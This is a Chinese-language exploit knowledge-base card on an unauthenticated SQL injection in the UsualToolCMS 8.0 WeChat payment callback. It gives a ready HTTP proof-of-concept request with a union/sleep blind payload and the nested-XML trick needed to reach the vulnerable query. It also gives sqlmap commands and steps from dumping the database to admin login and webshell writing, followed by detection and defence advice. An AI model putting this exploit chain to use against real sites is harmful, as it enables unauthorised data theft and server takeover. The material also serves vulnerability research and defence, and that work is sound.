---
id: web-generic-sqli-usualtool-wechat-notify-xml-out-trade-no
title: UsualToolCMS 8.0 前台微信支付回调 notify.php：php://input XML 的 out_trade_no 直入 SQL，双层嵌套可时间盲注拖库
type: scenario
domain: web
path: web/generic/sqli
technique: usualtoolcms-wechat-notify-xml-out-trade-no-sqli
tags:
- web
- sqli
- php
- cms
- usualtoolcms
- payment-callback
- xml
- time-based-blind
- unauth
cve: []
severity: high
confidence: high
affected_versions: UsualToolCMS 8.0
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1231
  verified_at: '2026-12-14T07:44:14+08:00'
  notes: 已对照原文及全部12张图片核对：源码行号、双层XML解析差异、sleep约5.5秒、sqlmap选n后识别、官方demo取到current_user均与图片一致；affected_versions按标题明确标注的8.0填写
url: /docs/web/generic/sqli/web-generic-sqli-usualtool-wechat-notify-xml-out-trade-no/
draft: false
kb_aliases:
- UsualToolCMS SQL 注入
- payment/wechat/notify.php 注入
- 微信支付回调 out_trade_no 注入
- 双层 XML 嵌套 SQL 注入
- php://input XML 拼接 SQL
---

## 一句话结论

UsualToolCMS 8.0 前台微信支付回调 `payment/wechat/notify.php` 免登录读取 `php://input` 原始 XML，`WxPayResults::Init` 解析出的 `out_trade_no` 未过滤直接拼进 `SELECT * FROM cms_order WHERE ordernum='$out_trade_no' and state='0'`；把参数包进双层 XML 根节点 `<aa><out_trade_no>…</out_trade_no></aa>` 使解析数组出现该键，payload 闭合单引号后即可 union + sleep 时间盲注拖库。

## 原理

- **入口与数据流**：`notify.php` 是微信支付异步通知回调，面向支付平台，不做登录校验。第 7 行 `$xml = file_get_contents("php://input")` 读取原始请求体，第 10 行 `WxPayResults::Init($xml)` 把 XML 解析成关联数组，第 20 行取 `$result["out_trade_no"]`，第 28 行直接拼接：`$query="SELECT * FROM \`cms_order\` WHERE ordernum='$out_trade_no' and state='0'";`，第 29 行 `mysqli_query` 执行。整条链既没有该 CMS 其它入口使用的 sqlcheck 过滤，也没有转义或预处理。
- **为什么必须双层 XML 嵌套**：`WxPayResults::Init` 只把 XML 根节点下的一级子元素映射为数组键。直接提交 `<out_trade_no>payload</out_trade_no>` 时根节点本身即 out_trade_no，解析结果是 `Array([0]=>payload)`，取不到 `$result["out_trade_no"]`；包一层 `<aa><out_trade_no>payload</out_trade_no></aa>` 后解析结果才是 `Array([out_trade_no]=>payload)`，payload 才真正进入 SQL。
- **为什么是时间盲注**：回调接口只返回统一 XML（return_code/return_msg/sign），不回显查询结果；`cms_order` 表为空时 union 行也不会被渲染。原文用 `-1' union select 1,2,...,14 and sleep(5)#`：`-1'` 闭合 `ordernum='`，union 第 14 列表达式 `14 and sleep(5)` 被求值触发延迟，`#` 注释掉尾部 `' and state='0'`，响应延迟约 5.5 秒即证明注入成立。列数 14 按 `cms_order` 表列数构造，可用 order by 或逐列增减确定。
- **黑盒确认解析行为**：原文在源码第 10 行后临时加 `print_r($result);exit;`，单层 XML 得到 `Array([0]=>…)`、双层得到 `Array([out_trade_no]=>…)`，直接绕过对 `WxPayResults::Init` 的逆向；线上无源码时以 sleep 延迟作为判据。
- **原文验证**：本地实例用 sqlmap 自定义注入点 `XML (generic) #1*` 配合 `--technique=T` 跑出注入，后端 MySQL >= 5.0.12；随后对官方 demo 站同样打通并取到 current_user（`usualtoolcmsdemo@localhost`）。原文测试环境 PHP 5.6.9 / Apache 2.4.39，仅为环境信息，非受影响版本声明。
- **为什么成立**：支付回调参数来自请求体，攻击者可完全控制；拼接进单引号字符串上下文后，`'` 即可逃逸，MySQL 对注释 `#` 与 union 均支持，故无过滤时注入面完整。

## 触发条件

- 目标部署 UsualToolCMS 8.0（原文标题标注版本，其它版本以实际源码为准），`payment/wechat/notify.php` 可公网访问。
- 无需任何登录或会话（支付回调天然未鉴权）。
- 请求体以原始 XML 传入 `php://input`（`Content-Type` 写成 `application/x-www-form-urlencoded` 也不影响，PHP 只在特定类型下才解析 body）。
- 数据库账户对 `cms_order` 及同库其它表有 SELECT 权限（默认同库同账户，成立）。

## 利用步骤

1. 确认 `payment/wechat/notify.php` 可达，POST 任意 XML 观察是否返回统一回调 XML。
2. 判解析层级：单层 `<out_trade_no>123*</out_trade_no>` 无效果时改双层 `<aa><out_trade_no>123*</out_trade_no></aa>`；注入判据用 sleep 延迟。
3. 构造时间盲注：`<aa><out_trade_no>-1' union select 1,2,3,4,5,6,7,8,9,10,11,12,13,14 and sleep(5)#</out_trade_no></aa>`，响应延迟约 5 秒。
4. 用 sqlmap 抓包保存请求文件，`--dbms=mysql --technique=T` 跑库名、表名、字段与数据；sqlmap 询问是否扩展 MySQL 全量测试（extending provided level/risk values）时选 `n`，原文经验：一路回车跑不出，选 n 后成功识别时间盲注。
5. 取出管理员密码哈希等数据后登录后台；后台 `a_templetex.php?x=m` 可继续写 webshell（见关联卡）。

## PoC

```http
POST /payment/wechat/notify.php HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
Content-Length: 101

<aa><out_trade_no>-1' union select 1,2,3,4,5,6,7,8,9,10,11,12,13,14 and sleep(5)#</out_trade_no></aa>
```

响应延迟约 5 秒即注入成立。sqlmap：`sqlmap -r notify.txt --dbms=mysql --technique=T --current-user`（注入点标记为 `XML (generic) #1*`）。

## 变体与关联

- 同 CMS 还存在一处套路完全相同的注入点（原文提及未展开）；审计时在 payment 等回调目录搜 `file_get_contents("php://input")` 后接 `mysqli_query` 的拼接。
- 后台 getshell 链见 [[web-generic-file-upload-usualtool-templetex-file-put-contents]]（同产品，`cmsadmin/a_templetex.php?x=m` 参数直入 `file_put_contents` 写 PHP）。
- 通用变体：支付回调/异步通知类接口常以原始 XML/JSON 体接收参数，若在验签之前就用回调字段查库，即形成未授权注入面；无回显时用 `union select …,sleep(N)` 保证延迟稳定，比布尔盲注更省请求。
- 若目标对单引号有过滤，可改试数字型上下文、宽字节或注释绕过；本例原文确认无任何过滤。

## 检测与防御

- 检测：`payment/wechat/notify.php` 的请求体含 union/select/sleep 等 SQL 关键字；`Content-Type` 与 XML 体不一致；响应时间呈 ~5 秒倍数；sqlmap 特征 User-Agent 与高频回调请求。
- 防御：`out_trade_no` 按订单号格式白名单校验并强制字符串处理，SQL 使用预处理绑定参数；回调必须先验签（支付平台证书/签名）再访问数据库；关闭错误回显；数据库账户最小权限；WAF 拦截 XML 体内的 SQL 关键字。
